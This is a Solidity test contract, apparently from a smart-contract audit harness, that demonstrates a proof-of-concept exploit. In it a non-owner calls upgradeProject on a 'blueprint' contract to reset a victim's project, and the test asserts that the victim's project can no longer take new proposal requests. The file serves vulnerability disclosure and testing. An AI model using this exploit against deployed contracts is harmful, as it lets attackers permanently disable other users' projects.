// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L03_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    bytes32 internal constant PID = bytes32(uint256(0x1234));

    function _setupVictimProject() private {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(
            PID, "base64RecParam", "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal setup: victim creates a project and proposal request.
        _setupVictimProject();
        bytes32 reqBefore = blueprint.getLatestProposalRequestID(VICTIM);
        assertTrue(reqBefore != bytes32(0), "setup failed");

        // Attacker (non-owner) resets the victim's project state.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", PID);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: the victim's project is now permanently bricked for
        // fresh proposal requests (setProjectId requires the project not to exist).
        vm.prank(VICTIM);
        vm.expectRevert();
        blueprint.createProjectIDAndProposalRequest(
            PID, "newParam", "https://server.example"
        );
    }
}
